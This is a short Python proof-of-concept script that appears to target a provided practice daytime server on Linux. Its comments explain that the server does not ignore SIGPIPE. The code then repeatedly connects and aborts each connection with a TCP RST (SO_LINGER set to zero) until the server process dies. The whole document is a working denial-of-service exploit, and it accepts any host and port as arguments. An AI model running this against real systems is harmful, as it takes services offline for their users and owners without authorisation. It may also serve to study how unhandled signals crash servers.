#!/usr/bin/env python3
# crash_daytime.py - crash the provided daytime_server on Linux.
#
# Why it works: daytime_server.cpp sends with plain send() (flags = 0) and,
# on Linux, never does signal(SIGPIPE, SIG_IGN). If the client aborts the
# connection with a TCP RST before the server's send() runs, send() raises
# SIGPIPE and the unhandled signal kills the server process.
#
# How the client forces a RST: SO_LINGER with a zero timeout makes close()
# send a RST instead of a normal FIN.
#
# usage: python3 crash_daytime.py [host] [port]
import socket
import struct
import sys

host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 1313

# LINGER on, timeout 0 -> close() sends a RST.
linger = struct.pack("ii", 1, 0)

for i in range(200):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, linger)
    try:
        s.connect((host, port))
    except OSError as e:
        print(f"attempt {i}: server is down ({e}) -- it crashed")
        sys.exit(0)
    s.close()  # immediate RST

print("sent 200 reset connections")
